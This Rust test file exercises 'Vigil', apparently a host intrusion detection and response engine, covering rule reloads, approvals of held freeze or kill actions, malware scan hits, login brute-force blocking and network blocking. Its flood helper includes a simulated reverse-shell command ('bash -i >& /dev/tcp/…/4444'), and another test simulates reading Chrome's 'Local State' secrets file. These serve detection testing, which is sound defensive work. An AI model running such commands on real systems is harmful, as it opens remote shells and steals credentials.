    assert_eq!(got, (16..=20).collect::<Vec<_>>(), "and then the end");
    let mut f = ask(&view, &ToCore::Decisions { limit: 5000, follow: true });
    let got: Vec<u64> = (0..20).map(|_| seq(&mut f).unwrap()).collect();
    assert_eq!(got, (1..=20).collect::<Vec<_>>());
    // Lost events are an alarm, so a new record.
    let (mut s, _) = sensor.accept().unwrap();
    write_msg(&mut s, &FromSensor::Health { drops_bulk: 0, drops_critical: 5, lag_ms: 0, away: 0 }).unwrap();
    assert_eq!(seq(&mut f), Some(21));
    stop.store(true, std::sync::atomic::Ordering::Relaxed);
    daemon.join().unwrap().unwrap();
}

fn rule_infos(e: &mut Engine) -> Vec<RuleInfo> {
    match e.handle_api(ToCore::Rules, 0).replies.as_slice() {
        [FromCore::Rules { rules }] => rules.clone(),
        other => panic!("{other:?}"),
    }
}

fn write_gui(env: &Env, text: &str) {
    std::fs::create_dir_all(env.etc().join("rules.d")).unwrap();
    std::fs::write(env.etc().join("rules.d/90-gui.toml"), text).unwrap();
}

#[test]
fn rules_lists_every_rule_with_its_state() {
    let env = Env::new("ruleslist", "", "");
    write_gui(&env, "disable = [\"app_server_spawns_shell\"]\nnotify_only = [\"server_spawns_shell\"]\n");
    let mut e = env.engine();
    let rules = rule_infos(&mut e);
    assert_eq!(rules.len(), vigil_core::rules::dsl::check::RuleSet::default().all_rules().len());
    let get = |id: &str| rules.iter().find(|r| r.id == id).unwrap().clone();
    let s = get("server_spawns_shell");
    assert_eq!((s.state.as_str(), s.on.as_str(), s.severity.as_str()), ("notify_only", "exec", "critical"));
    assert!(s.source.ends_with("90-gui.toml"), "{}", s.source);
    assert_eq!(s.respond, ["freeze", "kill"]);
    assert_eq!(s.title_tr, "Bir sunucu süreci kabuk başlattı");
    assert_eq!(get("app_server_spawns_shell").state, "off");
    assert!(get("reverse_shell_args").source.ends_with("rules.toml"));
    assert_eq!(get("reverse_shell_args").state, "default");
}

fn notify_only_everything() -> String {
    let ids: Vec<String> = vigil_core::rules::dsl::check::RuleSet::default().all_rules().iter().map(|r| format!("{:?}", r.id)).collect();
    format!("notify_only = [{}]\n", ids.join(", "))
}

#[test]
fn reload_rules_swaps_in_a_good_file() {
    let env = Env::new("reloadok", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let pid_before = std::process::id();
    write_gui(&env, &notify_only_everything());
    assert_eq!(e.handle_api(ToCore::ReloadRules, 0).replies, vec![FromCore::Ok]);
    assert!(executes(&attack(&mut e, env.service_cg)).is_empty(), "every rule only notifies now");
    assert_eq!(pid_before, std::process::id());
    let recs = decisions(&mut e);
    assert_eq!(recs.iter().filter(|r| r["kind"] == "rules_reload").count(), 1, "{recs:?}");
}

#[test]
fn a_bad_rules_file_keeps_the_old_rules() {
    let env = Env::new("reloadbad", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    write_gui(&env, "notify_only = \"no_such_rule\"\n");
    match e.handle_api(ToCore::ReloadRules, 0).replies.as_slice() {
        [FromCore::Error { message }] => assert!(message.contains("90-gui.toml"), "{message}"),
        other => panic!("{other:?}"),
    }
    assert!(!executes(&attack(&mut e, env.service_cg)).is_empty(), "the old rules still act");
}

#[test]
fn the_view_socket_lists_rules_but_cannot_reload() {
    let env = Env::new("rulesview", "", "");
    let mut e = env.engine();
    assert!(matches!(e.handle_view_api(ToCore::Rules, 1000).replies.as_slice(), [FromCore::Rules { .. }]));
    assert!(matches!(e.handle_view_api(ToCore::ReloadRules, 1000).replies.as_slice(), [FromCore::Error { .. }]));
    assert!(matches!(e.handle_api(ToCore::ReloadRules, 1000).replies.as_slice(), [FromCore::Error { .. }]), "root only");
}

#[test]
fn an_off_rule_keeps_its_title_after_reload() {
    let env = Env::new("reloadtitle", "", "");
    let mut e = env.engine();
    write_gui(&env, "disable = [\"server_spawns_shell\"]\n");
    assert_eq!(e.handle_api(ToCore::ReloadRules, 0).replies, vec![FromCore::Ok]);
    let s = rule_infos(&mut e).into_iter().find(|r| r.id == "server_spawns_shell").unwrap();
    assert_eq!((s.state.as_str(), s.title.as_str()), ("off", "A server process started a shell"));
    let out = e.handle_api(ToCore::AddException { case: None, rule: "server_spawns_shell".into(), exe: Some("/usr/bin/true".into()), note: String::new() }, 0);
    assert!(!matches!(out.replies.first(), Some(FromCore::Error { .. })), "an off rule is still a known rule: {:?}", out.replies);
}

fn status_of(e: &mut Engine) -> StatusReport {
    match e.handle_api(ToCore::Status, 0).replies.as_slice() {
        [FromCore::Status { status }] => status.clone(),
        other => panic!("{other:?}"),
    }
}

#[test]
fn set_ceiling_survives_a_restart() {
    let env = Env::new("ceiling", "mode = \"enforce\"\n", "");
    {
        let mut e = env.engine();
        assert_eq!(status_of(&mut e).ceiling, "remediate");
        assert_eq!(e.handle_api(ToCore::SetCeiling { ceiling: "contain".into() }, 0).replies, vec![FromCore::Ok]);
        assert!(decisions(&mut e).iter().any(|r| r["kind"] == "ceiling_change"));
        assert!(matches!(e.handle_api(ToCore::SetCeiling { ceiling: "everything".into() }, 0).replies.as_slice(), [FromCore::Error { .. }]));
    }
    let mut e = env.engine();
    assert_eq!(status_of(&mut e).ceiling, "contain");
    let acts = executes(&attack(&mut e, env.service_cg));
    assert!(acts.iter().any(|(_, _, a)| matches!(a, Action::FreezeProcess { .. })), "{acts:?}");
    assert!(!acts.iter().any(|(_, _, a)| matches!(a, Action::KillProcessTree { .. })), "kill is above the contain ceiling: {acts:?}");
}

#[test]
fn a_change_through_pkexec_is_logged_with_the_user() {
    let env = Env::new("actor", "", "");
    let mut e = env.engine();
    let req = ToCore::As { uid: 1000, via: "pkexec".into(), req: Box::new(ToCore::SetMode { mode: Mode::Enforce }) };
    assert_eq!(e.handle_api(req, 0).replies, vec![FromCore::Ok]);
    let recs = decisions(&mut e);
    let m = recs.iter().find(|r| r["kind"] == "mode_change").expect("mode change recorded");
    assert_eq!((m["by_uid"].as_u64(), m["via"].as_str()), (Some(1000), Some("pkexec")), "{m}");
    assert_eq!(e.handle_api(ToCore::SetMode { mode: Mode::Shadow }, 0).replies, vec![FromCore::Ok]);
    let recs = decisions(&mut e);
    let last = recs.iter().rev().find(|r| r["kind"] == "mode_change").unwrap();
    assert!(last.get("via").is_none() && last["by_uid"] == 0, "a direct change has no via: {last}");
}

#[test]
fn as_is_checked() {
    let env = Env::new("asrules", "", "");
    let mut e = env.engine();
    let wrap = |via: &str, req: ToCore| ToCore::As { uid: 1000, via: via.into(), req: Box::new(req) };
    let is_err = |out: ApiOutcome| matches!(out.replies.as_slice(), [FromCore::Error { .. }]);
    assert!(is_err(e.handle_view_api(wrap("pkexec", ToCore::PanicOff), 1000)), "view socket");
    assert!(is_err(e.handle_api(wrap("pkexec", ToCore::PanicOff), 1000)), "not root");
    assert!(is_err(e.handle_api(wrap("pkexec", wrap("pkexec", ToCore::PanicOff)), 0)), "nested");
    assert!(is_err(e.handle_api(wrap("doas", ToCore::PanicOff), 0)), "unknown via");
    assert!(is_err(e.handle_api(wrap("sudo", ToCore::Events { limit: 5, follow: true }), 0)), "only changes are wrapped");
    assert!(!is_err(e.handle_api(wrap("sudo", ToCore::ReloadRules), 0)));
}

#[test]
fn status_reports_the_last_decision_seq() {
    let env = Env::new("lastseq", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let before = status_of(&mut e).last_seq;
    attack(&mut e, env.service_cg);
    assert!(status_of(&mut e).last_seq > before);
}

/// Case and id of every held action.
fn held(e: &mut Engine) -> Vec<(u64, String)> {
    let FromCore::Actions { actions } = e.handle_api(ToCore::Actions, 0).replies.remove(0) else { panic!() };
    actions.into_iter().filter(|a| a.status == "held").map(|a| (a.case, a.id)).collect()
}

/// 34 services of one unit each start a reverse shell: the last ones are
/// over the limit per rule.
fn flood(e: &mut Engine, cg: u64) {
    let snap = |pid: u32, parent: u32, path: &str, cg| ev(k(pid), cg, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: image(path), argv: vec![path.into()], argv_truncated: false }));
    e.on_event(snap(1, 0, "/usr/lib/systemd/systemd", 1), 1);
    for i in 0..34u32 {
        e.on_event(snap(400 + i, 1, "/usr/bin/bash", cg), 2 + u64::from(i) * 10);
        e.on_event(
            ev(k(400 + i), cg, EventKind::Exec(ExecEvent {
                filename: "/bin/bash".into(),
                image: image("/usr/bin/bash"),
                interpreter: None,
                argv: vec!["bash".into(), "-c".into(), format!("bash -i >& /dev/tcp/1.2.3.{i}/4444 0>&1")],
                argv_truncated: false,
                parent: k(1),
                verdict: Verdict::Allowed,
            stdin: Default::default(), stdout: Default::default(),
        })),
            3 + u64::from(i) * 10,
        );
    }
}

#[test]
fn a_held_action_runs_when_the_owner_approves_it() {
    let env = Env::new("approve", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    flood(&mut e, env.service_cg);
    let h = held(&mut e);
    assert!(!h.is_empty());
    assert_eq!(status_of(&mut e).held, h.len());
    let (case, id) = h[0].clone();
    // The process forked since: its child is taken in.
    let pid = 400 + (0..34).find(|i| {
        let FromCore::Case { case: c } = e.handle_api(ToCore::Case { id: case }, 0).replies.remove(0) else { panic!() };
        c["processes"].as_array().unwrap().iter().any(|p| p["pid"] == 400 + i)
    }).unwrap();
    e.on_event(ev(k(pid), env.service_cg, EventKind::Fork(ForkEvent { child: k(900), shares: false })), 1000);
    // The view socket cannot approve.
    assert!(e.handle_view_api(ToCore::Approve { action_id: Some(id.clone()), case: None }, 1000).commands.is_empty());
    let out = e.handle_api(ToCore::As { uid: 1000, via: "pkexec".into(), req: Box::new(ToCore::Approve { action_id: Some(id.clone()), case: None }) }, 0);
    assert_eq!(out.replies, vec![FromCore::Ok]);
    let ex = executes(&out.commands);
    assert_eq!(ex.len(), 1);
    assert_eq!(ex[0].0, id);
    assert!(matches!(&ex[0].2, Action::FreezeProcess { targets, .. } | Action::KillProcessTree { targets } if targets.contains(&k(pid)) && targets.contains(&k(900))), "{ex:?}");
    let rec = decisions(&mut e).into_iter().find(|r| r["kind"] == "approval").expect("logged");
    assert_eq!((rec["by_uid"].as_u64(), rec["seq"].as_u64(), rec["case_id"].as_u64()), (Some(1000), Some(ex[0].1), Some(case)));
    // Once is enough.
    assert!(matches!(&e.handle_api(ToCore::Approve { action_id: Some(id), case: None }, 0).replies[0], FromCore::Error { .. }));
}

#[test]
fn an_approval_checks_the_present_state() {
    let env = Env::new("approve-late", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    flood(&mut e, env.service_cg);
    let h = held(&mut e);
    for i in 0..34u32 {
        e.on_event(ev(k(400 + i), env.service_cg, EventKind::Exit(ExitEvent { exit_code: 0 })), 2000);
    }
    let out = e.handle_api(ToCore::Approve { action_id: Some(h[0].1.clone()), case: None }, 0);
    assert!(matches!(&out.replies[0], FromCore::Error { message } if message.contains("have ended")), "{:?}", out.replies);
    assert!(out.commands.is_empty());
    e.expire(3000);
    assert_eq!(held(&mut e), vec![], "the owner is not asked about processes that ended");
    e.handle_api(ToCore::SetMode { mode: Mode::Shadow }, 0);
    let out = e.handle_api(ToCore::Approve { action_id: Some(h[1].1.clone()), case: None }, 0);
    assert!(matches!(&out.replies[0], FromCore::Error { message } if message.contains("shadow")), "{:?}", out.replies);
    assert!(out.commands.is_empty());
}

#[test]
fn a_process_that_became_protected_is_not_touched_by_an_approval() {
    let env = Env::new("approve-prot", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    flood(&mut e, env.service_cg);
    let h = held(&mut e);
    e.set_own_pids((400..434).collect());
    let out = e.handle_api(ToCore::Approve { action_id: Some(h[0].1.clone()), case: None }, 0);
    assert!(matches!(&out.replies[0], FromCore::Error { message } if message.contains("not_protected")), "{:?}", out.replies);
    assert!(out.commands.is_empty());
}

#[test]
fn an_approval_never_takes_the_owners_session_with_it() {
    // Review 2026-12-22: the responder takes the whole tree below a target.
    let env = Env::new("approve-session", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    flood(&mut e, env.service_cg);
    let (case, id) = held(&mut e)[0].clone();
    let FromCore::Case { case: c } = e.handle_api(ToCore::Case { id: case }, 0).replies.remove(0) else { panic!() };
    let pid = c["processes"].as_array().unwrap().iter().filter_map(|p| p["pid"].as_u64()).find(|p| *p >= 400).unwrap() as u32;
    e.on_event(ev(k(pid), env.service_cg, EventKind::Fork(ForkEvent { child: k(900), shares: false })), 1000);
    e.set_session_leaders(vec![900]);
    let out = e.handle_api(ToCore::Approve { action_id: Some(id.clone()), case: None }, 0);
    assert!(matches!(&out.replies[0], FromCore::Error { message } if message.contains("pid 900")), "{:?}", out.replies);
    assert!(out.commands.is_empty());
    // Not lost: once the session is over it can still be approved.
    e.on_event(ev(k(900), env.service_cg, EventKind::Exit(ExitEvent { exit_code: 0 })), 1100);
    let out = e.handle_api(ToCore::Approve { action_id: Some(id), case: None }, 0);
    assert_eq!(executes(&out.commands).len(), 1, "{:?}", out.replies);
}

#[test]
fn a_scanner_match_opens_a_case_and_only_notifies() {
    let env = Env::new("scanhit", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    attack(&mut e, env.service_cg);
    let hit = || ToCore::ScanHit { process: k(11), path: "/tmp/x".into(), sha256: "ab".into(), signature: "mirai".into(), title: "Mirai botnet".into(), severity: "high".into() };
    let out = e.handle_api(hit(), 0);
    assert!(matches!(out.replies[..], [FromCore::Ok]) && executes(&out.commands).is_empty());
    let d = decisions(&mut e);
    assert!(d.iter().any(|r| r["kind"] == "decision" && r.to_string().contains("malware_signature")), "logged");
    let by_pid = |pid| match hit() {
        ToCore::ScanHit { path, sha256, signature, title, severity, .. } => ToCore::ScanHit { process: ProcessKey { pid, start_time_ns: 0 }, path, sha256, signature, title, severity },
        _ => unreachable!(),
    };
    assert!(matches!(e.handle_api(by_pid(11), 0).replies[..], [FromCore::Ok]), "found in /proc");
    assert!(matches!(e.handle_api(by_pid(4_000_000), 0).replies[..], [FromCore::Error { .. }]), "unknown process");
    assert!(matches!(e.handle_api(hit(), 1000).replies[..], [FromCore::Error { .. }]), "root only");
    assert!(matches!(e.handle_view_api(hit(), 0).replies[..], [FromCore::Error { .. }]), "not on the view socket");
}

#[test]
fn a_file_with_a_listed_hash_is_contained() {
    let hit = |pid, path: &str, signature: &str| ToCore::ScanHit { process: k(pid), path: path.into(), sha256: "ab".into(), signature: signature.into(), title: "windigo (eset)".into(), severity: "high".into() };
    let run = |config: &str, path: &str, hit_path: &str, signature: &str| {
        let env = Env::new("scanhash", config, "");
        let mut e = env.engine();
        // A file of its own: systemd's is protected.
        let own = |pid: u32, path: &str| {
            let mut i = image(path);
            i.file.ino = u64::from(pid);
            i
        };
        let snap = |pid, parent, path: &str, cg| ev(k(pid), cg, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: own(pid, path), argv: vec![path.into()], argv_truncated: false }));
        e.on_event(snap(1, 0, "/usr/lib/systemd/systemd", 1), 1);
        e.on_event(snap(40, 1, path, env.service_cg), 2);
        let out = e.handle_api(hit(40, hit_path, signature), 0);
        assert!(matches!(out.replies[..], [FromCore::Ok]));
        executes(&out.commands).into_iter().map(|(_, _, a)| a).collect::<Vec<_>>()
    };
    let enforce = "mode = \"enforce\"\n";
    let acts = run(enforce, "/tmp/x", "/tmp/x", "listed_hash");
    assert!(matches!(&acts[..], [Action::FreezeProcess { targets, .. }, Action::DenyExec { .. }] if *targets == [k(40)]), "{acts:?}");
    // A script: the interpreter that runs it is frozen, never denied.
    let acts = run(enforce, "/usr/bin/python3", "/tmp/x.py", "listed_hash");
    assert!(matches!(&acts[..], [Action::FreezeProcess { .. }]), "{acts:?}");
    assert!(run(enforce, "/tmp/x", "/tmp/x", "yara:listed_hash").is_empty(), "patterns can be wrong");
    assert!(run("mode = \"enforce\"\nlisted_hash = \"notify\"\n", "/tmp/x", "/tmp/x", "listed_hash").is_empty(), "the owner's choice");
    assert!(run("mode = \"shadow\"\n", "/tmp/x", "/tmp/x", "listed_hash").is_empty());
}

#[test]
fn a_scan_report_is_one_alarm() {
    let env = Env::new("scanreport", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let r = || ToCore::ScanReport { count: 3, files: vec![("/home/u/x".into(), "Mirai botnet".into())], arrived: false };
    assert!(matches!(e.handle_view_api(r(), 0).replies[..], [FromCore::Error { .. }]));
    assert!(matches!(e.handle_api(r(), 0).replies[..], [FromCore::Ok]));
    // Refused, so the scanner does not take it for delivered.
    assert!(matches!(e.handle_api(r(), 0).replies[..], [FromCore::Error { .. }]));
    let a: Vec<_> = decisions(&mut e).into_iter().filter(|r| r["alarm"] == "malware_files").collect();
    assert!(a.len() == 1 && a[0]["summary"]["en"].as_str().unwrap().contains("/home/u/x (Mirai botnet) (+2)"), "{a:?}");
}

#[test]
fn an_address_that_guesses_passwords_is_kept_out() {
    use vigil_proto::ipc::LoginNews;
    let news = |what, a: &str| ToCore::Login { what, user: "ro\u{1b}ot".into(), addr: Some(a.parse().unwrap()), failures: 12 };
    let brute = |a: &str| news(LoginNews::BruteForce { known: false }, a);
    let blocks = |out: &vigil_core::engine::ApiOutcome| -> Vec<(String, u64)> {
        out.commands.iter().filter_map(|c| match c {
            ToResponder::Execute { action: Action::BlockSource { addr }, expires_in_secs, action_id, .. } => Some((format!("{addr} {action_id}"), expires_in_secs.unwrap())),
            _ => None,
        }).collect()
    };
    let env = Env::new("logins", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let b = blocks(&e.handle_api(brute("203.0.113.9"), 0));
    assert!(b.len() == 1 && b[0].0.starts_with("203.0.113.9 l-") && b[0].1 == 3600, "{b:?}");
    let id = b[0].0.split(' ').nth(1).unwrap().to_string();
    assert!(blocks(&e.handle_api(brute("203.0.113.9"), 0)).is_empty(), "already kept out");
    // The owner lifts it: not again.
    e.on_responder(FromResponder::Done { action_id: id.clone(), undo: Some(id.clone()), error: None });
    let out = e.handle_api(ToCore::Undo { action_id: Some(id.clone()), case: None }, 0);
    assert!(matches!(&out.commands[..], [ToResponder::Undo { action_id }] if *action_id == id));
    e.on_responder(FromResponder::Undone { action_id: id, error: None });
    assert!(blocks(&e.handle_api(brute("203.0.113.9"), 0)).is_empty());
    // Not the local network, and not where the owner logs in from.
    assert!(blocks(&e.handle_api(brute("192.168.1.7"), 0)).is_empty());
    assert!(blocks(&e.handle_api(news(LoginNews::BruteForce { known: true }, "203.0.113.10"), 0)).is_empty());
    assert_eq!(decisions(&mut e).iter().filter(|r| r["alarm"] == "login_brute_force").count(), 1);
    // At most ten new ones a minute; the helper says it again.
    let n = (20..40).filter(|i| !blocks(&e.handle_api(brute(&format!("203.0.113.{i}")), 0)).is_empty()).count();
    assert!((9..=10).contains(&n), "{n}");
    assert!(matches!(e.handle_api(brute("203.0.113.99"), 0).replies[..], [FromCore::Error { .. }]));
    let d = decisions(&mut e);
    let r = d.iter().find(|r| r["kind"] == "login_block").unwrap();
    assert!(r["summary"]["en"].as_str().unwrap().contains("12 wrong passwords from 203.0.113.9") && r["user"] == "ro[1b]ot".replace("[1b]", ""), "{r}");
    assert!(matches!(e.handle_api(news(LoginNews::AfterFailures, "203.0.113.9"), 0).replies[..], [FromCore::Ok]));
    assert!(matches!(e.handle_view_api(brute("203.0.113.98"), 0).replies[..], [FromCore::Error { .. }]));
    assert!(matches!(e.handle_api(brute("203.0.113.98"), 1000).replies[..], [FromCore::Error { .. }]), "root only");
    // Shadow mode writes it once and does nothing.
    let env = Env::new("logins-shadow", "mode = \"shadow\"\n", "");
    let mut e = env.engine();
    assert!(e.handle_api(brute("203.0.113.9"), 0).commands.is_empty() && e.handle_api(brute("203.0.113.9"), 0).commands.is_empty());
    assert_eq!(decisions(&mut e).iter().filter(|r| r["kind"] == "login_block" && r["shadow"] == true).count(), 1);
    let env = Env::new("logins-off", "mode = \"enforce\"\nlogin_block_minutes = 0\n", "");
    assert!(blocks(&env.engine().handle_api(brute("203.0.113.9"), 0)).is_empty());
}

#[test]
fn a_listed_file_cannot_be_started_after_it_arrived() {
    let key = |ino| vigil_proto::FileKey { dev: 9, ino, generation: 1, ctime_sec: 5, ctime_nsec: 0, subvol: 0 };
    let hit = |ino, path: &str| ToCore::ListedFile { file: key(ino), path: path.into(), sha256: "ab".repeat(32), title: "a miner".into() };
    let env = Env::new("listed-file", "mode = \"enforce\"\n", "");
    let mut e = env.engine();
    let out = e.handle_api(hit(70, "/tmp/x"), 0);
    let [ToResponder::Execute { action: Action::DenyExec { file }, action_id, .. }] = &out.commands[..] else { panic!("{:?}", out.commands) };
    assert!(*file == key(70) && action_id.starts_with("l-"));
    assert!(e.handle_api(hit(70, "/tmp/hardlink"), 0).commands.is_empty(), "denied already");
    assert!(e.handle_api(hit(71, "/usr/bin/x"), 0).commands.is_empty(), "never a system file");
    let r = decisions(&mut e).into_iter().find(|r| r["kind"] == "file_deny").unwrap();
    assert!(r["summary"]["en"].as_str().unwrap().contains(&format!("[vigil undo {action_id}]")), "{r}");
    assert!(matches!(e.handle_view_api(hit(72, "/tmp/y"), 0).replies[..], [FromCore::Error { .. }]));
    for (name, cfg) in [("lf-shadow", "mode = \"shadow\"\n"), ("lf-notify", "mode = \"enforce\"\nlisted_hash = \"notify\"\n")] {
        assert!(Env::new(name, cfg, "").engine().handle_api(hit(70, "/tmp/x"), 0).commands.is_empty(), "{name}");
    }
    // The same file, about to run: the gate waits for the answer.
    let start = |ino, path: &str| ToCore::ListedStart { file: key(ino), path: path.into(), sha256: "ab".repeat(32), title: "a miner".into() };
    let said = |e: &mut Engine| decisions(e).iter().filter(|r| r["kind"] == "file_deny").count();
    let before = said(&mut e);
    let out = e.handle_api(start(70, "/tmp/x"), 0);
    assert!(out.commands.is_empty() && out.replies == [FromCore::Start { allowed: false }], "denied already: {out:?}");
    assert_eq!(said(&mut e), before);
    let out = e.handle_api(start(73, "/home/u/new"), 0);
    assert!(matches!(out.commands[..], [ToResponder::Execute { action: Action::DenyExec { .. }, .. }]) && out.replies == [FromCore::Start { allowed: false }], "{out:?}");
    let starts: Vec<bool> = decisions(&mut e).iter().filter(|r| r["kind"] == "file_deny").map(|r| r["starts"] == true).collect();
    assert_eq!(starts, [false, true], "the owner is told at once about a start");
    assert_eq!(e.handle_api(start(74, "/usr/bin/x"), 0).replies, [FromCore::Start { allowed: true }], "never a system file");
    // Many copies use up what Vigil may do in a minute, not this answer.
    for i in 100..200 {
        assert_eq!(e.handle_api(start(i, "/tmp/copy"), 0).replies, [FromCore::Start { allowed: false }], "{i}");
    }
    assert!(matches!(e.handle_view_api(start(72, "/tmp/y"), 0).replies[..], [FromCore::Error { .. }]));
    for (name, cfg) in [("ls-shadow", "mode = \"shadow\"\n"), ("ls-notify", "mode = \"enforce\"\nlisted_hash = \"notify\"\n"), ("ls-low", "mode = \"enforce\"\nceiling = \"notify\"\n")] {
        let env = Env::new(name, cfg, "");
        let mut e = env.engine();
        for _ in 0..5 {
            let out = e.handle_api(start(70, "/tmp/x"), 0);
            assert!(out.commands.is_empty() && out.replies == [FromCore::Start { allowed: true }], "{name}: {out:?}");
        }
        assert!(said(&mut e) <= 1, "{name}: told once, not at every start");
    }
    // The scanner's own report about new files is another alarm than the
    // scheduled one: both are heard.
    let report = |arrived| ToCore::ScanReport { count: 1, files: vec![("/tmp/x".into(), "a miner".into())], arrived };
    assert!([true, false].map(report).into_iter().all(|r| matches!(e.handle_api(r, 0).replies[..], [FromCore::Ok])));
}

#[test]
fn an_option_set_at_runtime_survives_a_restart_and_the_others_follow_the_file() {
    let env = Env::new("options", "mode = \"enforce\"\nlogin_block_minutes = 30\n", "");
    let set = |e: &mut Engine, name: &str, value: &str| e.handle_api(ToCore::SetOption { name: name.into(), value: value.into() }, 0).replies;
    {
        let mut e = env.engine();
        assert_eq!(status_of(&mut e).options["login_block_minutes"], "30");
        assert_eq!(set(&mut e, "listed_hash", "notify"), [FromCore::Ok]);
        assert!(decisions(&mut e).iter().any(|r| r["kind"] == "option_change" && r["to"] == "notify"));
        for (n, v) in [("listed_hash", "maybe"), ("login_block_minutes", "-1"), ("login_block_minutes", "99999"), ("mode", "shadow")] {
            assert!(matches!(set(&mut e, n, v).as_slice(), [FromCore::Error { .. }]), "{n}={v}");
        }
        let view = e.handle_view_api(ToCore::SetOption { name: "listed_hash".into(), value: "contain".into() }, 1000);
        assert!(matches!(view.replies.as_slice(), [FromCore::Error { .. }]));
    }
    let toml = env.root.join("etc/vigil.toml");
    std::fs::write(&toml, std::fs::read_to_string(&toml).unwrap().replace("= 30", "= 0")).unwrap();
    let mut e = env.engine();
    let o = status_of(&mut e).options;
    assert_eq!((o["listed_hash"].as_str(), o["login_block_minutes"].as_str()), ("notify", "0"));
}

#[test]
fn events_that_passed_without_core_are_told_once() {
    let env = Env::new("away", "", "");
    let mut e = env.engine();
    for away in [0, 108, 108] {
        e.set_health(0, 0, 10, 1_000_000_000);
        e.set_away(away);
    }
    let told: Vec<_> = decisions(&mut e).into_iter().filter(|r| r["kind"] == "alarm").map(|r| (r["alarm"].clone(), r["detail"].clone())).collect();
    assert_eq!(told, [(serde_json::json!("core_was_away"), serde_json::json!("108"))]);
}

#[test]
fn the_owner_keeps_a_program_off_the_network() {
    let env = Env::new("net-block", "mode = \"shadow\"\n", "");
    let key = |ino| vigil_proto::FileKey { dev: 9, ino, generation: 1, ctime_sec: 5, ctime_nsec: 0, subvol: 0 };
    let block = |path: &str, ino: u64| ToCore::NetBlock { path: path.into(), file: Some(key(ino)) };
    let mut e = env.engine();
    // Shadow mode is about what Vigil does by itself.
    let out = e.handle_api(block("/opt/x", 70), 0);
    let [ToResponder::Execute { action: Action::DenyNet { file, path }, action_id, .. }] = &out.commands[..] else { panic!("{:?}", out.commands) };
    assert!(*file == key(70) && path == "/opt/x");
    e.on_responder(FromResponder::Done { action_id: action_id.clone(), undo: Some(action_id.clone()), error: None });
    for (path, ino, uid) in [("/opt/x", 70, 0), ("relative", 1, 0), ("/opt/y", 71, 1000)] {
        let o = e.handle_api(block(path, ino), uid);
        assert!(o.commands.is_empty() && matches!(o.replies[..], [FromCore::Error { .. }]), "{path}");
    }
    assert!(matches!(e.handle_view_api(block("/opt/y", 71), 0).replies[..], [FromCore::Error { .. }]));
    let list = |e: &mut Engine| match e.handle_view_api(ToCore::Net, 1000).replies.remove(0) {
        FromCore::Net { programs } => programs,
        r => panic!("{r:?}"),
    };
    assert!(list(&mut e).iter().any(|p| p.program == "/opt/x" && p.blocked));
    // PID 1 starts everything: its program would take the machine along.
    let init = Image { path: "/usr/lib/systemd/systemd".into(), path_truncated: false, file: key(90), flags: Default::default() };
    e.on_event(ev(k(1), 1, EventKind::Snapshot(SnapshotEvent { parent: k(0), image: init, argv: vec![], argv_truncated: false })), 1);
    for (path, ino) in [("/usr/lib/systemd/systemd", 91), ("/sbin/hardlink", 90)] {
        assert!(e.handle_api(block(path, ino), 0).commands.is_empty(), "{path}");
    }
    // An upgrade: another file at the same path.
    let exec = |ino: u64, foreign: bool| {
        let mut image = Image { path: "/opt/x".into(), path_truncated: false, file: key(ino), flags: Default::default() };
        image.flags.other_mnt_ns = foreign;
        ev(k(50), 1, EventKind::Exec(ExecEvent { filename: "/opt/x".into(), image, interpreter: None, argv: vec!["x".into()], argv_truncated: false, parent: k(1), verdict: Verdict::Allowed, stdin: Default::default(), stdout: Default::default() }))
    };
    assert!(e.on_event(exec(70, false), 1).is_empty() && e.on_event(exec(80, true), 2).is_empty());
    let c = e.on_event(exec(80, false), 3);
    assert!(matches!(&c[..], [ToResponder::Execute { action: Action::DenyNet { file, .. }, .. }] if *file == key(80)), "{c:?}");
    assert!(e.on_event(exec(80, false), 4).is_empty());
    // Letting it back lifts both.
    let out = e.handle_api(ToCore::NetAllow { path: "/opt/x".into() }, 0);
    assert_eq!(out.commands.len(), 2);
    for c in out.commands {
        let ToResponder::Undo { action_id } = c else { panic!() };
        e.on_responder(FromResponder::Undone { action_id, error: None });
    }
    assert!(list(&mut e).iter().all(|p| !p.blocked));
    assert!(e.on_event(exec(81, false), 5).is_empty());
}

#[test]
fn a_script_above_the_reader_is_stopped_but_nothing_protected() {
    let run = |leaders: Vec<u32>| {
        let env = Env::new("scripts", "mode = \"enforce\"\n", "");
        let mut e = env.engine();
        let mut snap = |pid: u32, parent: u32, path: &str, argv: &[&str]| {
            let mut i = image(path);
            i.file.ino = u64::from(pid);
            e.on_event(ev(k(pid), 1, EventKind::Snapshot(SnapshotEvent { parent: k(parent), image: i, argv: argv.iter().map(|s| s.to_string()).collect(), argv_truncated: false })), 1);
        };
        snap(1, 0, "/usr/lib/systemd/systemd", &["init"]);
        snap(20, 1, "/usr/bin/node", &["node", "/usr/bin/npm", "install", "x"]);
        snap(30, 20, "/usr/bin/bash", &["sh", "-c", "cat key"]);
        snap(31, 30, "/usr/bin/sleep", &["sleep"]);
        snap(40, 30, "/usr/bin/cat", &["cat", "key"]);
        e.set_session_leaders(leaders);
        let file = FileAccessEvent { file: image("k").file, path: "/home/u/.config/google-chrome/Local State".into(), class: "browser_secrets".into(), write: false, op: Default::default(), denied: false };
        let ex = executes(&e.on_event(ev(k(40), 1, EventKind::FileAccess(file)), 5));
        // Two rules, so two freezes in one case: together they count.
        let (mut targets, mut scripts) = (Vec::new(), Vec::new());
        for (_, _, a) in ex {
            let Action::FreezeProcess { targets: t, scripts: s } = a else { continue };
            assert_eq!(t[0], k(40), "the reader comes first");
            targets.extend(t);
            scripts.extend(s);
        }
        let pids = |v: Vec<ProcessKey>| {
            let mut v: Vec<u32> = v.iter().map(|k| k.pid).collect();
            v.sort();
            v.dedup();
            v
        };
        (pids(targets), pids(scripts))
    };
    assert_eq!(run(vec![]), (vec![20, 30, 31, 40], vec![30]), "the whole installation");
    // The owner's session runs below it: only the reader and its script.
    assert_eq!(run(vec![31]), (vec![40], vec![30]));
    assert_eq!(run(vec![30]), (vec![31, 40], vec![]));
}

